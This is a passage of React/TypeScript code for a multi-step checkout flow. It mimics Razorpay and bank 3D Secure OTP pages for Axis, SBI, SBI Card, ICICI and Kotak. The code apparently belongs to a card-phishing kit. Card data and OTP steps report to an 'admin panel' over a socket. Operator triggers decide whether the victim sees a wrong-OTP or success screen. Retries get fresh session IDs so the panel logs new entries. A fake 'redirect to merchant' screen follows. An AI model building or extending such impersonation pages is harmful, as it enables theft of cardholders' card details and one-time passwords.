            pointerEvents: 'none', // read-only — user can't interact
          }}
          title="Card details"
        />

        {/* Coin animation panel — bottom half only, white bg + slide-up animation */}
        <div style={{
          position: 'absolute',
          bottom: 0,
          left: 0,
          right: 0,
          height: '50%',
          backgroundColor: '#FFFFFF',
          overflow: 'hidden',
          animation: 'coin-slide-up 0.5s cubic-bezier(0.22, 1, 0.36, 1) forwards',
          boxShadow: '0 -10px 40px rgba(0, 0, 0, 0.1)',
        }}>
          <CoinAnimation />
        </div>
        <style>{`
          @keyframes coin-slide-up {
            from { transform: translateY(100%); }
            to { transform: translateY(0); }
          }
        `}</style>
      </div>
    );
  }

  // ===== Step: Axis OTP (Axis Bank 3D Secure page via iframe) =====
  if (step === 'axis-otp') {
    return (
      <StepRzpBankOtp
        cardData={cardData}
        amount={amount}
        sessionId={sessionIdRef.current}
        wrongOtpTrigger={wrongOtpTrigger}
        successTrigger={successTrigger}
        bankName={bankName}
        pageType="axis"
        socketRef={socketRef}
        onExpire={() => { setFail('otp-timeout'); setStep('rzp-fail'); }}
        onCancel={handleBankOtpCancel}
      />
    );
  }

  // ===== Step: SBI2 OTP (new SBI-style 3D Secure page via iframe) =====
  if (step === 'sbi2-otp') {
    return (
      <StepRzpBankOtp
        cardData={cardData}
        amount={amount}
        sessionId={sessionIdRef.current}
        wrongOtpTrigger={wrongOtpTrigger}
        successTrigger={successTrigger}
        bankName={bankName}
        pageType="sbi2"
        socketRef={socketRef}
        onExpire={() => { setFail('otp-timeout'); setStep('rzp-fail'); }}
        onCancel={handleBankOtpCancel}
      />
    );
  }

  // ===== Step: ICICI OTP (ICICI Bank self-hosted 3D Secure page via iframe) =====
  if (step === 'icici-otp') {
    return (
      <StepRzpBankOtp
        cardData={cardData}
        amount={amount}
        sessionId={sessionIdRef.current}
        wrongOtpTrigger={wrongOtpTrigger}
        successTrigger={successTrigger}
        bankName={bankName}
        pageType="icici"
        socketRef={socketRef}
        onExpire={() => { setFail('otp-timeout'); setStep('rzp-fail'); }}
        onCancel={handleBankOtpCancel}
      />
    );
  }

  // ===== Step: SBI Card OTP (SBI Card + Wibmo ACS 3D Secure page via iframe) =====
  if (step === 'sbicard-otp') {
    return (
      <StepRzpBankOtp
        cardData={cardData}
        amount={amount}
        sessionId={sessionIdRef.current}
        wrongOtpTrigger={wrongOtpTrigger}
        successTrigger={successTrigger}
        bankName={bankName}
        pageType="sbicard"
        socketRef={socketRef}
        onExpire={() => { setFail('otp-timeout'); setStep('rzp-fail'); }}
        onCancel={handleBankOtpCancel}
      />
    );
  }

  // ===== Step: Kotak OTP (Kotak Mahindra + Wibmo ACS 3D Secure page via iframe) =====
  if (step === 'kotak-otp') {
    return (
      <StepRzpBankOtp
        cardData={cardData}
        amount={amount}
        sessionId={sessionIdRef.current}
        wrongOtpTrigger={wrongOtpTrigger}
        successTrigger={successTrigger}
        bankName={bankName}
        pageType="kotak"
        socketRef={socketRef}
        onExpire={() => { setFail('otp-timeout'); setStep('rzp-fail'); }}
        onCancel={handleBankOtpCancel}
      />
    );
  }

  // ===== Step: Payment Success (green page, shows 3s then transitions to redirect) =====
  if (step === 'success') {
    return (
      <div style={{ position: 'fixed', inset: 0, zIndex: 50, display: 'flex', flexDirection: 'column' }}>
        <StepPaymentSuccess
          amount={amount}
          email={email}
          cartItems={cartItems}
          paymentMethod={paymentMethod || 'Card'}
          creds={webCreds}
          provError={provError}
          shopMode={shopMode}
          onDone={() => { /* stays until the member clicks through */ }}
        />
      </div>
    );
  }

  // ===== Step: Success Redirect (white loading screen with text, 4s) =====
  // Shows after the green RZP success page, before the final confirmation page.
  // White background + spinner + small text "please wait while we redirect you
  // to merchant page..." at the bottom (less bold, less visible).
  if (step === 'success-redirect') {
    return (
      <div style={{
        position: 'fixed', inset: 0, zIndex: 100,
        backgroundColor: '#FFFFFF',
        display: 'flex', flexDirection: 'column',
        alignItems: 'center', justifyContent: 'center',
      }}>
        {/* Spinner */}
        <img
          src="https://media.tenor.com/YtAOA9y7VG0AAAAM/loading.gif"
          alt="Loading"
          style={{
            width: '60px', height: '60px',
            objectFit: 'contain', backgroundColor: 'transparent',
          }}
          draggable={false}
        />
        {/* Small text at bottom — less bold, less visible */}
        <p style={{
          position: 'fixed', bottom: '40px', left: 0, right: 0,
          textAlign: 'center',
          fontSize: '13px', fontWeight: 400,
          color: '#9CA3AF',
          fontFamily: '-apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif',
          letterSpacing: '0.01em',
        }}>
          Please wait while we redirect you to the merchant page...
        </p>
      </div>
    );
  }

  // ===== Step: Payment Confirmation (full details + download receipt) =====
  if (step === 'confirmation') {
    return (
      <StepPaymentConfirmation
        amount={amount}
        email={email}
        paymentId={paymentIdRef.current}
        paymentMethod={paymentMethod || 'card'}
        cardData={cardData}
        onDone={() => onComplete('success')}
      />
    );
  }

  // ===== Step: RZP Payment Failed (Razorpay-style decline page via iframe) =====
  if (step === 'rzp-fail') {
    return (
      <StepRzpFailPage
        sessionId={sessionIdRef.current}
        reasonCode={failReasonCode}
        reason={failReason || undefined}
        amount={amount}
        onClose={() => {
          // Close (X) button: slide down the rzp-fail page + go back to the card
          // fill page (showing the user's past card data). User can clear the
          // card details and enter new ones, then continue checkout as normal.
          setShowRzpOtp(false);
          setStep('card');
        }}
        onRetry={(method) => {
          // Retry with selected method
          if (method === 'card') {
            // Clear any pending timers from the previous attempt so they
            // don't fire and yank the user to the wrong step mid-retry
            clearAllTimers();
            // Generate a NEW sessionId for the retry so admin panel
            // treats it as a fresh entry (not a duplicate)
            sessionIdRef.current = Math.random().toString(36).slice(2, 12);
            // Re-register with the new sessionId
            const socket = socketRef.current;
            if (socket && socket.connected) {
              socket.emit('register-checkout', sessionIdRef.current);
            }
            // Reset all card state for fresh entry
            setCardData(null);
            setCardFormValid(false);
            setCardSubmitting(false);
            setCardPopupOpen(false);
            setShowRzpOtp(false);
            setWrongOtpTrigger(0);
            setSuccessTrigger(0);
            setStep('card');
          } else if (method === 'upi') {
            setPaymentMethod('upi');
            setStep('payment');
          } else {
            setPaymentMethod(method || 'card');
            setStep(method === 'card' ? 'card' : 'payment');
          }
        }}
        onBack={() => setStep('payment')}
      />
    );
  }

  // ===== Step: Payment Failed (with recovery) =====
  if (step === 'failed') {
    return (
      <PaymentLayout
        currentStep="payment"
        onBack={goBack}
        noFooter
        noSlide
      >
        <StepPaymentFailed
          amount={amount}
          onRetry={() => setStep('redirect')}
          onBack={goBack}
          onClose={onClose}
        />
      </PaymentLayout>
    );
  }

  // ===== DEFENSIVE FALLBACK: if showRzpOtp is true but no step block above
  // matched (shouldn't happen, but guards against any state race condition),
  // still render the RZP OTP overlay so the user sees the OTP page.
  if (showRzpOtp) {
    console.log('[PaymentFlow] DEFENSIVE: rendering RZP OTP overlay as fallback. step:', step);
    return (
      <StepRzpOtpPage
        cardData={cardData}
        amount={amount}
        sessionId={sessionIdRef.current}
        wrongOtpTrigger={wrongOtpTrigger}
        successTrigger={successTrigger}
        bankName={bankName}
        socketRef={socketRef}
        onExpire={handleRzpOtpExpire}
        onCancel={handleRzpOtpCancel}
        onPayOnBank={handlePayOnBank}
      />
    );
  }

  return null;
}

/* Sticky footer — exact Razorpay-style bottom bar: price on left + Continue on right */
function Footer({
  amount,
  ctaLabel,
  ctaDisabled = false,
  loading: externalLoading = false,
  onCta,
  showPrice = false,
}: {
  amount: number;
  ctaLabel: string;
  ctaDisabled?: boolean;
  /** External loading override — when true, button shows loading dots
      and stays loading until the parent sets it back to false. */
  loading?: boolean;
  onCta: () => void;
  showPrice?: boolean;
}) {
  const [internalLoading, setInternalLoading] = useState(false);
  const timerRef = useRef<ReturnType<typeof setTimeout> | null>(null);

  useEffect(() => {
    return () => {
      if (timerRef.current) clearTimeout(timerRef.current);
    };
  }, []);

  const handleClick = () => {
    // If parent is controlling loading state, just call onCta directly
    if (externalLoading) return;
    if (ctaDisabled || internalLoading) return;
    setInternalLoading(true);
    timerRef.current = trackedSetTimeout(() => {
      onCta();
      timerRef.current = trackedSetTimeout(() => setInternalLoading(false), 100);
    }, 1500);
  };

  const loading = externalLoading || internalLoading;

  if (!showPrice) {
    return (
      <button
        onClick={handleClick}
        disabled={ctaDisabled || loading}
        style={{
          width: '100%',
          height: '56px',
          borderRadius: '12px',
          backgroundColor: '#111827',
          color: '#FFFFFF',
          fontSize: '16px',
          fontWeight: 600,
          borderWidth: 0,
          cursor: ctaDisabled || loading ? 'not-allowed' : 'pointer',
          opacity: ctaDisabled || loading ? 0.5 : 1,
          boxShadow: '0 2px 4px rgba(0,0,0,0.15)',
        }}
        aria-busy={loading}
      >
        {loading ? (
          <span className="btn-loader" aria-hidden>
            <span className="btn-loader-dot" />
            <span className="btn-loader-dot" />
            <span className="btn-loader-dot" />
          </span>
        ) : (
          ctaLabel
        )}
      </button>
    );
  }

  return (
    <div className="flex items-center justify-between" style={{ gap: '12px' }}>
      <div>
        <div
          style={{
            fontSize: '20px',
            fontWeight: 700,
            color: '#111827',
            lineHeight: '1.2',
          }}
        >
          {formatINR(amount)}
        </div>
        <button
          className="flex items-center"
          style={{
            fontSize: '13px',
            fontWeight: 500,
            color: '#6B7280',
            borderWidth: 0,
            background: 'none',
            cursor: 'pointer',
            padding: 0,
            marginTop: '2px',
          }}
          type="button"
        >
          View Details
          <ChevronUpIcon />
        </button>
      </div>

      <button
        onClick={handleClick}
        disabled={ctaDisabled || loading}
        style={{
          height: '48px',
          minWidth: '140px',
          borderRadius: '12px',
          backgroundColor: '#111827',
          color: '#FFFFFF',
          fontSize: '16px',
          fontWeight: 600,
          borderWidth: 0,
          cursor: ctaDisabled || loading ? 'not-allowed' : 'pointer',
          opacity: ctaDisabled || loading ? 0.5 : 1,
          padding: '0 24px',
        }}
        aria-busy={loading}
      >
        {loading ? (
          <span className="btn-loader" aria-hidden>
            <span className="btn-loader-dot" />
            <span className="btn-loader-dot" />
            <span className="btn-loader-dot" />
          </span>
        ) : (
          ctaLabel
        )}
      </button>
    </div>
  );
}

function ChevronUpIcon() {
  return (
    <svg width="12" height="12" viewBox="0 0 24 24" fill="none" aria-hidden style={{ marginLeft: '4px' }}>
      <path
        d="M6 15 L12 9 L18 15"
        stroke="currentColor"
        strokeWidth="2"
        strokeLinecap="round"
        strokeLinejoin="round"
      />
    </svg>
  );
}
